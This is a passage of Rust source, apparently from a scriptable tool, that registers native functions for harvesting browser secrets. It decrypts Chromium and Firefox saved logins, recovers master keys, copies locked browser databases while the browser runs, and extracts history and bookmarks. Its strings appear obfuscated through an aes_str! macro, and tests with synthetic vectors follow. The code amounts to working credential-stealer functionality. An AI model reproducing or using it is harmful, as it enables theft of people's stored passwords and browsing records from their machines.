    let mut iv = [0u8; 8];
    key.copy_from_slice(&k[..24]);
    iv.copy_from_slice(&k[32..]);
    (key, iv)
}

#[cfg(feature = "dep-cred-native")]
fn tdes3_cbc_decrypt(key24: &[u8], iv8: &[u8], ct: &[u8]) -> Result<Vec<u8>, String> {
    use cbc::cipher::{block_padding::Pkcs7, BlockDecryptMut, KeyIvInit};
    if key24.len() != 24 {
        return Err(format!("{}{}", aes_str!("Error: 3DES key must be 24 bytes, got "), key24.len()));
    }
    if iv8.len() != 8 {
        return Err(format!("{}{}", aes_str!("Error: 3DES IV must be 8 bytes, got "), iv8.len()));
    }
    if ct.is_empty() || ct.len() % 8 != 0 {
        return Err(aes_str!("Error: 3DES ciphertext not block-aligned"));
    }
    type Tdes3CbcDec = cbc::Decryptor<des::TdesEde3>;
    Tdes3CbcDec::new_from_slices(key24, iv8)
        .map_err(|e| format!("{}{}", aes_str!("Error: 3DES init: "), e))?
        .decrypt_padded_vec_mut::<Pkcs7>(ct)
        .map_err(|_| aes_str!("Error: 3DES decrypt/unpad failed"))
}

// AES-128-CBC with PKCS#7 (Chromium-on-Linux login values with the
// PBKDF2-derived 16-byte keyring key).
#[cfg(feature = "dep-cred-native")]
fn aes128_cbc_decrypt(key16: &[u8], iv16: &[u8], ct: &[u8]) -> Result<Vec<u8>, String> {
    use cbc::cipher::{block_padding::Pkcs7, BlockDecryptMut, KeyIvInit};
    if key16.len() != 16 {
        return Err(format!("{}{}", aes_str!("Error: AES-128 key must be 16 bytes, got "), key16.len()));
    }
    if ct.is_empty() || ct.len() % 16 != 0 {
        return Err(aes_str!("Error: AES ciphertext not block-aligned"));
    }
    type Aes128CbcDec = cbc::Decryptor<aes::Aes128>;
    Aes128CbcDec::new_from_slices(key16, iv16)
        .map_err(|e| format!("{}{}", aes_str!("Error: AES init: "), e))?
        .decrypt_padded_vec_mut::<Pkcs7>(ct)
        .map_err(|_| aes_str!("Error: AES decrypt/unpad failed"))
}

#[cfg(feature = "dep-cred-native")]
fn aes256_cbc_decrypt(key32: &[u8], iv16: &[u8], ct: &[u8]) -> Result<Vec<u8>, String> {
    use cbc::cipher::{block_padding::Pkcs7, BlockDecryptMut, KeyIvInit};
    if key32.len() != 32 {
        return Err(format!("{}{}", aes_str!("Error: AES-256 key must be 32 bytes, got "), key32.len()));
    }
    if iv16.len() != 16 {
        return Err(format!("{}{}", aes_str!("Error: AES IV must be 16 bytes, got "), iv16.len()));
    }
    if ct.is_empty() || ct.len() % 16 != 0 {
        return Err(aes_str!("Error: AES ciphertext not block-aligned"));
    }
    type Aes256CbcDec = cbc::Decryptor<aes::Aes256>;
    Aes256CbcDec::new_from_slices(key32, iv16)
        .map_err(|e| format!("{}{}", aes_str!("Error: AES init: "), e))?
        .decrypt_padded_vec_mut::<Pkcs7>(ct)
        .map_err(|_| aes_str!("Error: AES decrypt/unpad failed"))
}

// Decrypt a key4.db PBE entry (password-check or master-key slot) using the
// global salt and master password. The legacy 3DES path tries the canonical
// key3-style derivation first and falls back to plain PBKDF2-HMAC-SHA1,
// which some profile conversions produce.
#[cfg(feature = "dep-cred-native")]
fn decrypt_key4_entry(
    entry: &PbeEntry,
    global_salt: &[u8],
    master_password: &[u8],
) -> Result<Vec<u8>, String> {
    match entry.scheme {
        NssScheme::PbeSha1TripleDes => {
            let (key, iv) = nss_legacy_derive(global_salt, master_password, &entry.salt);
            if let Ok(pt) = tdes3_cbc_decrypt(&key, &iv, &entry.ciphertext) {
                return Ok(pt);
            }
            // Fallback: PBKDF2-HMAC-SHA1(global_salt || password), key=k[..24], iv=k[24..32].
            let mut pw = Vec::with_capacity(global_salt.len() + master_password.len());
            pw.extend_from_slice(global_salt);
            pw.extend_from_slice(master_password);
            let mut k = [0u8; 32];
            pbkdf2::pbkdf2_hmac::<sha1::Sha1>(&pw, &entry.salt, entry.iterations.max(1), &mut k);
            tdes3_cbc_decrypt(&k[..24], &k[24..32], &entry.ciphertext)
        }
        NssScheme::Pbes2Aes256 => {
            // NSS folds the master password through SHA-1 with the global
            // salt before PBKDF2-HMAC-SHA256.
            let mut hp_in = Vec::with_capacity(global_salt.len() + master_password.len());
            hp_in.extend_from_slice(global_salt);
            hp_in.extend_from_slice(master_password);
            let hp = sha1_digest(&hp_in);
            let mut key = [0u8; 32];
            pbkdf2::pbkdf2_hmac::<sha2::Sha256>(&hp, &entry.salt, entry.iterations.max(1), &mut key);
            aes256_cbc_decrypt(&key, &entry.iv, &entry.ciphertext)
        }
        _ => Err(aes_str!("Error: key4 entry uses a direct-cipher OID (expected a PBE wrapper)")),
    }
}

// Decrypt one logins.json value with the recovered master key. The IV is
// carried in the entry params; no password-based KDF is involved.
#[cfg(feature = "dep-cred-native")]
fn decrypt_login_value(master_key: &[u8], entry: &PbeEntry) -> Result<Vec<u8>, String> {
    match entry.scheme {
        NssScheme::PbeSha1TripleDes | NssScheme::DesEde3Cbc => {
            if master_key.len() < 24 {
                return Err(aes_str!("Error: master key too short for 3DES"));
            }
            tdes3_cbc_decrypt(&master_key[..24], &entry.iv, &entry.ciphertext)
        }
        NssScheme::Aes256Cbc | NssScheme::Pbes2Aes256 => {
            if master_key.len() < 32 {
                return Err(aes_str!("Error: master key too short for AES-256"));
            }
            aes256_cbc_decrypt(&master_key[..32], &entry.iv, &entry.ciphertext)
        }
    }
}

// ── Firefox NSS full chain ──────────────────────────────────────────────────
// key4.db: metadata('password').item1 = global salt, .item2 = ASN.1
// password-check entry; nssPrivate.a11 = ASN.1 master-key entry.
// logins.json: encryptedUsername/encryptedPassword are base64 DER values
// encrypted under the master key.

#[cfg(feature = "dep-cred-native")]
fn firefox_nss_decrypt(
    logins_json: &[u8],
    key4_db: &[u8],
    master_password: &[u8],
) -> Result<serde_json::Value, String> {
    let (global_salt, password_check, a11_entries) = with_temp_db(key4_db, |conn| {
        let mut gs: Vec<u8> = Vec::new();
        let mut pc: Vec<u8> = Vec::new();
        let mut a11s: Vec<Vec<u8>> = Vec::new();
        if let Ok(mut stmt) = conn.prepare("SELECT item1, item2 FROM metadata WHERE id = 'password'") {
            if let Ok(mut rows) = stmt.query([]) {
                if let Ok(Some(row)) = rows.next() {
                    gs = row.get::<_, Vec<u8>>(0).unwrap_or_default();
                    pc = row.get::<_, Vec<u8>>(1).unwrap_or_default();
                }
            }
        }
        if let Ok(mut stmt) = conn.prepare("SELECT a11 FROM nssPrivate") {
            if let Ok(rows) = stmt.query_map([], |row| row.get::<_, Vec<u8>>(0)) {
                for r in rows.flatten() {
                    if !r.is_empty() {
                        a11s.push(r);
                    }
                }
            }
        }
        Ok((gs, pc, a11s))
    })?;

    if global_salt.is_empty() {
        return Err(aes_str!("Error: key4.db has no global salt (metadata id='password' missing)"));
    }
    if password_check.is_empty() || a11_entries.is_empty() {
        return Err(aes_str!("Error: key4.db lacks password-check or nssPrivate entries"));
    }

    // Verify the master password against the password-check entry.
    let pc_entry = parse_pbe_entry(&password_check)?;
    let pc_clear = decrypt_key4_entry(&pc_entry, &global_salt, master_password)
        .map_err(|_| aes_str!("Error: password-check decrypt failed (wrong master password or unsupported KDF)"))?;
    if !pc_clear.starts_with(b"password-check") {
        return Err(aes_str!("Error: password-check mismatch: a master password is set (or the supplied password is wrong)"));
    }

    // Recover the master key from nssPrivate.a11.
    let mut master_key: Option<Vec<u8>> = None;
    let mut key_algo = aes_str!("unknown");
    for a11 in &a11_entries {
        let entry = match parse_pbe_entry(a11) {
            Ok(e) => e,
            Err(_) => continue,
        };
        if let Ok(pt) = decrypt_key4_entry(&entry, &global_salt, master_password) {
            let need = match entry.scheme {
                NssScheme::PbeSha1TripleDes => 24,
                _ => 32,
            };
            if pt.len() >= need {
                key_algo = match entry.scheme {
                    NssScheme::PbeSha1TripleDes => aes_str!("3des"),
                    _ => aes_str!("aes256"),
                };
                master_key = Some(pt);
                break;
            }
        }
    }
    let master_key = master_key
        .ok_or_else(|| aes_str!("Error: could not decrypt nssPrivate.a11 (unsupported entry scheme)"))?;

    let logins: serde_json::Value = serde_json::from_slice(logins_json)
        .map_err(|e| format!("{}{}", aes_str!("Error: logins.json parse failed: "), e))?;
    let arr = logins["logins"].as_array().cloned().unwrap_or_default();

    let mut rows = Vec::new();
    let mut decrypted = 0usize;
    for login in &arr {
        let hostname = login["hostname"].as_str().unwrap_or("").to_string();
        let mut row = serde_json::json!({ aes_str!("hostname").as_str(): hostname });
        for (field, out_key) in [("encryptedUsername", "username"), ("encryptedPassword", "password")] {
            let b64 = login[field].as_str().unwrap_or("");
            match BASE64.decode(b64)
                .map_err(|e| format!("{}{}", aes_str!("base64: "), e))
                .and_then(|der| parse_pbe_entry(&der))
                .and_then(|e| decrypt_login_value(&master_key, &e))
            {
                Ok(pt) => {
                    row[out_key] = serde_json::Value::String(String::from_utf8_lossy(&pt).to_string());
                }
                Err(e) => {
                    row[out_key] = serde_json::Value::String(String::new());
                    row[aes_str!("note").as_str()] = serde_json::Value::String(format!("{}{}", aes_str!("decrypt failed: "), e));
                }
            }
        }
        if row.get("note").is_none() {
            decrypted += 1;
        }
        rows.push(row);
    }

    Ok(serde_json::json!({
        aes_str!("source").as_str(): aes_str!("firefox_nss"),
        aes_str!("key_algo").as_str(): key_algo,
        aes_str!("logins").as_str(): arr.len(),
        aes_str!("decrypted").as_str(): decrypted,
        aes_str!("rows").as_str(): rows,
    }))
}

// ── Rhai registration ───────────────────────────────────────────────────────
//
// ── dep-cred-native gate ────────────────────────────────────────────────
// Feature ON: the real impl below. Feature OFF (skeleton): the same names
// registered as DEP_MISSING stubs (dep id "credpack"), so scripts fail at
// call time, never at load.

/// Register the crednative group on `engine`: the real natives when the
/// group is compiled in (feature `dep-cred-native`), otherwise DEP_MISSING
/// stubs. fix/real-gating: the real impl is cfg-gated OUT of skeleton
/// builds; a credpack dep must provide script-layer implementations
/// (dep_<id>_run) instead of re-activating native code.
pub fn register(engine: &mut Engine) {
    #[cfg(feature = "dep-cred-native")]
    if super::depstub::group_active(super::depstub::GROUP_CRED) {
        return register_real(engine);
    }
    register_stub(engine);
}

/// The real natives. Only compiled with the dep-cred-native feature
/// .
#[cfg(feature = "dep-cred-native")]
pub fn register_real(engine: &mut Engine) {

    // Decrypt a Chromium v10 AES-256-GCM value.
    // blob: base64 (or "hex:"-prefixed hex) of "v10"||nonce[12]||ct||tag[16].
    // key: base64 (or "hex:") 32-byte master key from
    // internal_chrome_masterkey_from_local_state.
    // Returns hex-encoded plaintext, or "Error: ..." (v20 app-bound blobs
    // fail with an explicit unsupported message).
    let chrome_gcm = |blob_in: &str, key_in: &str| -> String {
        let blob = match decode_carrier(blob_in) { Ok(b) => b, Err(e) => return e };
        let key = match decode_carrier(key_in) { Ok(k) => k, Err(e) => return e };
        match chrome_gcm_decrypt(&blob, &key) {
            Ok(pt) => hex::encode(pt),
            Err(e) => e,
        }
    };
    engine.register_fn(&aes_str!("internal_chrome_decrypt_v10"), chrome_gcm.clone());
    engine.register_fn(&aes_str!("internal_chrome_decrypt_v11"), chrome_gcm);

    // Unwrap the Chromium master key from a Local State JSON document.
    // Windows: os_crypt.encrypted_key is DPAPI-unwrapped. Linux: profiles
    // without os_crypt fall back to the PBKDF2("peanuts") keyring key.
    // Chrome >= 127 app-bound keys produce an honest unsupported error.
    // Returns the key bytes base64-encoded.
    engine.register_fn(&aes_str!("internal_chrome_masterkey_from_local_state"), |local_state_json: &str| -> String {
        match masterkey_from_local_state(local_state_json) {
            Ok(key) => BASE64.encode(&key),
            Err(e) => e,
        }
    });

    // Snapshot a locked SQLite database (a running browser keeps it locked):
    // copies the file plus -wal/-shm/-journal sidecars to a temp directory,
    // checkpoints the WAL into the copy, returns the consolidated bytes
    // base64-encoded. Temp files are always removed.
    engine.register_fn(&aes_str!("internal_sqlite_locked_read"), |path: &str| -> String {
        match sqlite_locked_read_bytes(path) {
            Ok(bytes) => BASE64.encode(&bytes),
            Err(e) => e,
        }
    });

    // Parse a Chromium Login Data database image (base64, from
    // internal_sqlite_locked_read) into JSON rows. Without a master key the
    // password_value blobs are reported as hex with a note.
    engine.register_fn(&aes_str!("internal_login_data_parse"), |bytes_b64: &str| -> String {
        let bytes = match decode_carrier(bytes_b64) { Ok(b) => b, Err(e) => return e };
        match parse_login_data(&bytes, None) {
            Ok(v) => serde_json::to_string(&v).unwrap_or_else(|_| aes_str!("[]")),
            Err(e) => e,
        }
    });

    // Same, with a master key (base64/hex carrier) for v10/v11 decrypt.
    engine.register_fn(&aes_str!("internal_login_data_parse"), |bytes_b64: &str, key_in: &str| -> String {
        let bytes = match decode_carrier(bytes_b64) { Ok(b) => b, Err(e) => return e };
        let key = match decode_carrier(key_in) { Ok(k) => k, Err(e) => return e };
        match parse_login_data(&bytes, Some(&key)) {
            Ok(v) => serde_json::to_string(&v).unwrap_or_else(|_| aes_str!("[]")),
            Err(e) => e,
        }
    });

    // Parse a history database image (Chromium urls or Firefox moz_places,
    // autodetected) into {"schema":..., "rows":[...]} JSON.
    engine.register_fn(&aes_str!("internal_history_parse"), |bytes_b64: &str| -> String {
        let bytes = match decode_carrier(bytes_b64) { Ok(b) => b, Err(e) => return e };
        match parse_history(&bytes) {
            Ok(v) => serde_json::to_string(&v).unwrap_or_else(|_| aes_str!("[]")),
            Err(e) => e,
        }
    });

    // Parse bookmarks: Chromium Bookmarks JSON or Firefox places.sqlite
    // (autodetected on the SQLite magic) into JSON rows {name,url,folder}.
    engine.register_fn(&aes_str!("internal_bookmarks_parse"), |bytes_b64: &str| -> String {
        let bytes = match decode_carrier(bytes_b64) { Ok(b) => b, Err(e) => return e };
        match parse_bookmarks(&bytes) {
            Ok(v) => serde_json::to_string(&v).unwrap_or_else(|_| aes_str!("[]")),
            Err(e) => e,
        }
    });

    // Full Firefox NSS decryption. Inputs are base64 (or "hex:"-prefixed)
    // carriers: logins.json content, key4.db image, master password bytes
    // ("" when none). Verifies the password-check entry, recovers the master
    // key (legacy 3DES or PBES2/AES-256) and decrypts every login. Wrong
    // master passwords and unsupported schemes produce honest errors.
    engine.register_fn(&aes_str!("internal_firefox_nss_decrypt"), |logins_b64: &str, key4_b64: &str, password_b64: &str| -> String {
        let logins = match decode_carrier(logins_b64) { Ok(b) => b, Err(e) => return e };
        let key4 = match decode_carrier(key4_b64) { Ok(b) => b, Err(e) => return e };
        let password = if password_b64.is_empty() {
            Vec::new()
        } else {
            match decode_carrier(password_b64) { Ok(b) => b, Err(e) => return e }
        };
        match firefox_nss_decrypt(&logins, &key4, &password) {
            Ok(v) => serde_json::to_string(&v).unwrap_or_else(|_| aes_str!("{}")),
            Err(e) => e,
        }
    });
}

/// Skeleton stubs: every gated name returns DEP_MISSING:credpack.
fn register_stub(engine: &mut Engine) {
    let d = super::depstub::DEP_CREDPACK;
    super::depstub::register_dep_stub(engine, d, &aes_str!("internal_chrome_decrypt_v10"));
    super::depstub::register_dep_stub(engine, d, &aes_str!("internal_chrome_decrypt_v11"));
    super::depstub::register_dep_stub(engine, d, &aes_str!("internal_chrome_masterkey_from_local_state"));
    super::depstub::register_dep_stub(engine, d, &aes_str!("internal_sqlite_locked_read"));
    super::depstub::register_dep_stub(engine, d, &aes_str!("internal_login_data_parse"));
    super::depstub::register_dep_stub(engine, d, &aes_str!("internal_history_parse"));
    super::depstub::register_dep_stub(engine, d, &aes_str!("internal_bookmarks_parse"));
    super::depstub::register_dep_stub(engine, d, &aes_str!("internal_firefox_nss_decrypt"));
}

// ── Tests ───────────────────────────────────────────────────────────────────
// Known-answer vectors were produced with independent tooling (NIST GCM,
// RFC 6070 PBKDF2, pycryptodome for 3DES/AES, and a from-scratch Python
// re-implementation of the NSS key3 derivation and ASN.1 shapes), so the
// Rust chain is checked against data it did not generate.
// Gated on dep-cred-native: the skeleton profile compiles this module to
// stubs, and `cargo test --no-default-features --features core` must stay
// green without the crypto chain.

#[cfg(all(test, feature = "dep-cred-native"))]
mod tests {
    use super::*;

    // Test fixtures generated independently (see comment above).
    const GS_HEX: &str = "000102030405060708090a0b0c0d0e0f10111213";
    const ITEM2_3DES_HEX: &str = "30403024060b2a864886f70d010c05010330150410303132333435363738396162636465660201010418f9738156c8255dd001034674892618c1c354b0cecf0cdf08";
    const A11_3DES_HEX: &str = "30483024060b2a864886f70d010c05010330150410616263646566676831323334353637380201010420a088bc2bb7119bd5b98f38f6ae6a3d0f47550eab8eb3ad8ee9976b4c8860eb53";
    const LOGIN_U_3DES_B64: &str = "MDAwHAYLKoZIhvcNAQwFAQMwDQQIaXZpdml2aXYCAQEEELUgfubxmk/D0qFQswPvTfo=";
    const LOGIN_P_3DES_B64: &str = "MCgwHAYLKoZIhvcNAQwFAQMwDQQIaXZpdml2aXYCAQEECGqKoDGEQGPN";
    const ITEM2_AES_HEX: &str = "308184306006092a864886f70d01050d3053303206092a864886f70d01050c3025041073616c7473616c7473616c7473616c74020203e8020120300a06082a864886f70d0209301d060960864801650304012a0410101112131415161718191a1b1c1d1e1f0420de04a7ffaf707d40f28e8a13ba6e4e4a430c12d99af78ddf3d02ee500406af97";
    const A11_AES_HEX: &str = "308194306006092a864886f70d01050d3053303206092a864886f70d01050c3025041073616c744273616c744273616c744221020203e8020120300a06082a864886f70d0209301d060960864801650304012a0410202122232425262728292a2b2c2d2e2f0430cf04aa90e8a01888392d9cd8b7a0ee6951584536f2cc0348968a778f4335aa688b0231ad874e253ecfb48e18082b6022";
    const LOGIN_U_AES_B64: &str = "MDEwHQYJYIZIAWUDBAEqBBAwMTIzNDU2Nzg5Ojs8PT4/BBAh6vAWQez+WF3clsRXB6Qo";
    const LOGIN_P_AES_B64: &str = "MDEwHQYJYIZIAWUDBAEqBBAwMTIzNDU2Nzg5Ojs8PT4/BBCYfildDTbWc98ppcZIbKGC";

    fn build_key4_db(global_salt: &[u8], item2: &[u8], a11: &[u8]) -> Vec<u8> {
        let dir = std::env::temp_dir().join(format!("rcm_test_{}", uuid::Uuid::new_v4()));
        fs::create_dir_all(&dir).unwrap();
        let db = dir.join("key4.db");
        {
            let conn = rusqlite::Connection::open(&db).unwrap();
            conn.execute_batch(
                "CREATE TABLE metadata (id PRIMARY KEY, item1, item2);
                 CREATE TABLE nssPrivate (a0, a1, a2, a10, a11, a12, a102);",
            )
            .unwrap();
            conn.execute(
                "INSERT INTO metadata (id, item1, item2) VALUES ('password', ?1, ?2)",
                rusqlite::params![global_salt, item2],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO nssPrivate (a0, a11) VALUES (x'00', ?1)",
                rusqlite::params![a11],
            )
            .unwrap();
        }
        let bytes = fs::read(&db).unwrap();
        let _ = fs::remove_dir_all(&dir);
        bytes
    }

    fn logins_json(user_b64: &str, pass_b64: &str) -> Vec<u8> {
        serde_json::json!({
            "logins": [{
                "hostname": "https://example.com",
                "encryptedUsername": user_b64,
                "encryptedPassword": pass_b64,
            }]
        })
        .to_string()
        .into_bytes()
    }

    // ── Primitive known-answer vectors ──────────────────────────────────────

    #[test]
    fn gcm_v10_nist_vector() {
        // NIST GCM, all-zero key/IV/plaintext (verified with two independent
        // libraries): ct = cea7403d4d606b6e074ec5d3baf39d18,
        // tag = d0d1c8a799996bf0265b98b5d48ab919.
        let mut blob = b"v10".to_vec();
        blob.extend_from_slice(&[0u8; 12]);
        blob.extend_from_slice(&hex::decode("cea7403d4d606b6e074ec5d3baf39d18d0d1c8a799996bf0265b98b5d48ab919").unwrap());
        let pt = chrome_gcm_decrypt(&blob, &[0u8; 32]).unwrap();
        assert_eq!(pt, vec![0u8; 16]);
    }

    #[test]
    fn gcm_blob_rejections() {
        // v20 app-bound: honest unsupported error.
        let mut blob = b"v20".to_vec();
        blob.extend_from_slice(&[0u8; 12 + 16 + 8]);
        let e = chrome_gcm_decrypt(&blob, &[0u8; 32]).unwrap_err();
        assert!(e.contains("app-bound"));
        // No v10/v11 prefix (long enough to reach the prefix check).
        let mut blob = b"xxx".to_vec();
        blob.extend_from_slice(&[0u8; 12 + 16 + 8]);
        let e = chrome_gcm_decrypt(&blob, &[0u8; 32]).unwrap_err();
        assert!(e.contains("no v10/v11 prefix"));
        // Bad key length.
        let mut blob = b"v10".to_vec();
        blob.extend_from_slice(&[0u8; 12 + 16 + 8]);
        let e = chrome_gcm_decrypt(&blob, &[0u8; 16]).unwrap_err();
        assert!(e.contains("32 bytes"));
    }

    #[test]
    fn pbkdf2_vectors() {
        // RFC 6070, PBKDF2-HMAC-SHA1, 1 iteration.
        let mut out = [0u8; 20];
        pbkdf2::pbkdf2_hmac::<sha1::Sha1>(b"password", b"salt", 1, &mut out);
        assert_eq!(hex::encode(out), "0c60c80f961f0e71f3a9b524af6012062fe037a6");
        // PBKDF2-HMAC-SHA256, 1 iteration (well-known vector).
        let mut out = [0u8; 32];
        pbkdf2::pbkdf2_hmac::<sha2::Sha256>(b"password", b"salt", 1, &mut out);
        assert_eq!(
            hex::encode(out),
            "120fb6cffcf8b32c43e7225256c4f837a86548c92ccc35480805987cb70be17b"
        );
    }

    #[test]
    fn nss_legacy_derive_kat() {
        // Independent Python implementation of the key3-style derivation.
        let gs = hex::decode(GS_HEX).unwrap();
        let (key, iv) = nss_legacy_derive(&gs, b"", b"0123456789abcdef");
        assert_eq!(hex::encode(key), "d244cdedc48f1464cf4bd8ba81d7f25da4d87bf3787e833c");
        assert_eq!(hex::encode(iv), "15c389a6c66b7de7");
    }

    #[test]
    fn des_single_block_kat() {
        // Classic DES vector: key 0123456789abcdef, "Now is t" -> 3fa40e8a984d4815.
        // (cbc re-exports the cipher traits; des stays a thin direct dep.)
        use cbc::cipher::{generic_array::GenericArray, BlockDecrypt, BlockEncrypt, KeyInit};
        let key: [u8; 8] = hex::decode("0123456789abcdef").unwrap().try_into().unwrap();
        let cipher = des::Des::new(&key.into());
        let mut block = GenericArray::clone_from_slice(b"Now is t");
        cipher.encrypt_block(&mut block);
        assert_eq!(hex::encode(block), "3fa40e8a984d4815");
        cipher.decrypt_block(&mut block);
        assert_eq!(&block[..], b"Now is t");
    }

    #[test]
    fn tdes3_cbc_kat() {
        // pycryptodome: 3DES-CBC(key, iv) over PKCS7-padded plaintext.
        let key = hex::decode("0123456789abcdeffedcba987654321089abcdef01234567").unwrap();
        let iv = hex::decode("0123456789abcdef").unwrap();
        let ct = hex::decode("d9f0661828d0780cb10b81c1681c25190ae38647fcc7c534e0845dc97361ec20").unwrap();
        let pt = tdes3_cbc_decrypt(&key, &iv, &ct).unwrap();
        assert_eq!(pt, b"Now is the time for all ");
    }

    #[test]
    fn aes256_cbc_kat() {
        // pycryptodome: AES-256-CBC over PKCS7-padded plaintext.
        let key: Vec<u8> = (0u8..32).collect();
        let iv: Vec<u8> = (0u8..16).collect();
        let ct = hex::decode("e23fc0b91c7bd64425c559736e9b0c58485ec1d6a71e615932325d6506ec3700").unwrap();
        let pt = aes256_cbc_decrypt(&key, &iv, &ct).unwrap();
        assert_eq!(pt, b"0123456789abcdef");
    }

    // ── ASN.1 / PBE entry parsing ───────────────────────────────────────────

    #[test]
    fn der_parse_3des_entry_roundtrip() {
        // Synthetic key4 password-check entry (Python-generated).
        let der = hex::decode(ITEM2_3DES_HEX).unwrap();
        let entry = parse_pbe_entry(&der).unwrap();
        assert_eq!(entry.scheme, NssScheme::PbeSha1TripleDes);
        assert_eq!(entry.salt, b"0123456789abcdef");
        assert_eq!(entry.iterations, 1);
        assert_eq!(entry.ciphertext.len(), 24);
    }

    #[test]
    fn der_parse_pbes2_entry() {
        let der = hex::decode(ITEM2_AES_HEX).unwrap();
        let entry = parse_pbe_entry(&der).unwrap();
        assert_eq!(entry.scheme, NssScheme::Pbes2Aes256);
        assert_eq!(entry.salt, b"saltsaltsaltsalt");
        assert_eq!(entry.iterations, 1000);
        assert_eq!(entry.iv, (16u8..32).collect::<Vec<u8>>());
        assert_eq!(entry.ciphertext.len(), 32);
    }

    #[test]
    fn der_rejects_garbage() {
        assert!(parse_pbe_entry(b"").is_err());
        assert!(parse_pbe_entry(&[0x30, 0x05, 0x01]).is_err());
        assert!(parse_der(&[0x1f, 0x00]).is_err()); // multi-byte tag
    }

    // ── Full NSS chains against independently generated fixtures ────────────

    #[test]
    fn nss_chain_legacy_3des() {
        let gs = hex::decode(GS_HEX).unwrap();
        let item2 = hex::decode(ITEM2_3DES_HEX).unwrap();
        let a11 = hex::decode(A11_3DES_HEX).unwrap();
        let key4 = build_key4_db(&gs, &item2, &a11);
        let logins = logins_json(LOGIN_U_3DES_B64, LOGIN_P_3DES_B64);
        let out = firefox_nss_decrypt(&logins, &key4, b"").unwrap();
        assert_eq!(out["key_algo"], "3des");
        assert_eq!(out["decrypted"], 1);
        assert_eq!(out["rows"][0]["hostname"], "https://example.com");
        assert_eq!(out["rows"][0]["username"], "testuser");
        assert_eq!(out["rows"][0]["password"], "s3cret!");
    }

    #[test]
    fn nss_chain_pbes2_aes256() {
        let gs = hex::decode(GS_HEX).unwrap();
        let item2 = hex::decode(ITEM2_AES_HEX).unwrap();
        let a11 = hex::decode(A11_AES_HEX).unwrap();
        let key4 = build_key4_db(&gs, &item2, &a11);
        let logins = logins_json(LOGIN_U_AES_B64, LOGIN_P_AES_B64);
        let out = firefox_nss_decrypt(&logins, &key4, b"").unwrap();
        assert_eq!(out["key_algo"], "aes256");
        assert_eq!(out["decrypted"], 1);
        assert_eq!(out["rows"][0]["username"], "modernuser");
        assert_eq!(out["rows"][0]["password"], "passw0rd!");
    }

    #[test]
    fn nss_chain_wrong_password_fails_honestly() {
        let gs = hex::decode(GS_HEX).unwrap();
        let item2 = hex::decode(ITEM2_3DES_HEX).unwrap();
        let a11 = hex::decode(A11_3DES_HEX).unwrap();
        let key4 = build_key4_db(&gs, &item2, &a11);
        let logins = logins_json(LOGIN_U_3DES_B64, LOGIN_P_3DES_B64);
        let e = firefox_nss_decrypt(&logins, &key4, b"hunter2").unwrap_err();
        assert!(e.contains("password-check"));
    }

    // ── Locked-SQLite snapshot ──────────────────────────────────────────────

    #[test]
    fn locked_read_sees_wal_rows() {
        let dir = std::env::temp_dir().join(format!("rcm_test_{}", uuid::Uuid::new_v4()));
        fs::create_dir_all(&dir).unwrap();
        let db = dir.join("live.db");
        let wal_path = format!("{}-wal", db.to_string_lossy());
        // Writer stays open with rows sitting in the WAL: the DB file alone
        // does not have them, so only a sidecar-aware snapshot can see them.
        {
            let writer = rusqlite::Connection::open(&db).unwrap();
            writer.execute_batch("PRAGMA journal_mode=WAL;").unwrap();
            writer.execute_batch("CREATE TABLE t (v TEXT);").unwrap();
            for i in 0..64 {
                writer
                    .execute("INSERT INTO t (v) VALUES (?1)", rusqlite::params![format!("row{}", i)])
                    .unwrap();
            }
            assert!(Path::new(&wal_path).is_file(), "WAL file must exist for this test");

            let snap = sqlite_locked_read_bytes(&db.to_string_lossy()).unwrap();
            let count = with_temp_db(&snap, |conn| {
                let n: i64 = conn
                    .query_row("SELECT COUNT(*) FROM t", [], |r| r.get(0))
                    .map_err(|e| format!("Error: {}", e))?;
                Ok(n)
            })
            .unwrap();
            assert_eq!(count, 64);
        }
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn locked_read_missing_file() {
        let e = sqlite_locked_read_bytes("/nonexistent/definitely-not-here.db").unwrap_err();
        assert!(e.contains("not a file"));
    }

    // ── Login Data / History / Bookmarks parsers ────────────────────────────

    #[test]
    fn login_data_parse_with_v10_key() {
        use aes_gcm::{aead::Aead, Aes256Gcm, KeyInit, Nonce};
        let key = [7u8; 32];
        let cipher = Aes256Gcm::new((&key).into());
        let nonce = [3u8; 12];
        let mut blob = b"v10".to_vec();
        blob.extend_from_slice(&nonce);
        blob.extend_from_slice(&cipher.encrypt(Nonce::from_slice(&nonce), b"hunter2".as_ref()).unwrap());

        let dir = std::env::temp_dir().join(format!("rcm_test_{}", uuid::Uuid::new_v4()));
        fs::create_dir_all(&dir).unwrap();
        let db = dir.join("Login Data");
        {
            let conn = rusqlite::Connection::open(&db).unwrap();
            conn.execute_batch(
                "CREATE TABLE logins (origin_url TEXT, username_value TEXT, password_value BLOB,
                 date_created INTEGER, date_last_used INTEGER, times_used INTEGER);",
            )
            .unwrap();
            conn.execute(
                "INSERT INTO logins VALUES ('https://ex.com', 'alice', ?1, 100, 200, 3)",
                rusqlite::params![blob],
            )
            .unwrap();
        }
        let bytes = fs::read(&db).unwrap();
        let _ = fs::remove_dir_all(&dir);

        let rows = parse_login_data(&bytes, Some(&key)).unwrap();
        assert_eq!(rows[0]["url"], "https://ex.com");
        assert_eq!(rows[0]["username"], "alice");
        assert_eq!(rows[0]["password"], "hunter2");
        assert_eq!(rows[0]["times_used"], 3);

        // Without a key the blob is reported, not decrypted.
        let rows = parse_login_data(&bytes, None).unwrap();
        assert_eq!(rows[0]["note"], "no_master_key");
        assert!(rows[0]["password_encrypted"].as_str().unwrap().starts_with("763130")); // "v10"
    }

    #[test]
    fn login_data_parse_linux_cbc_key() {
        // Linux scheme: 16-byte PBKDF2 keyring key, AES-128-CBC, IV = 16 spaces.
        use cbc::cipher::{block_padding::Pkcs7, BlockEncryptMut, KeyIvInit};
        let key = [5u8; 16];
        let iv = [0x20u8; 16];
        type Aes128CbcEnc = cbc::Encryptor<aes::Aes128>;
        let ct = Aes128CbcEnc::new_from_slices(&key, &iv)
            .unwrap()
            .encrypt_padded_vec_mut::<Pkcs7>(b"linuxpw");
        let mut blob = b"v10".to_vec();
        blob.extend_from_slice(&ct);

        let dir = std::env::temp_dir().join(format!("rcm_test_{}", uuid::Uuid::new_v4()));
        fs::create_dir_all(&dir).unwrap();
        let db = dir.join("Login Data");
        {
            let conn = rusqlite::Connection::open(&db).unwrap();
            conn.execute_batch("CREATE TABLE logins (origin_url TEXT, username_value TEXT, password_value BLOB);").unwrap();
            conn.execute(
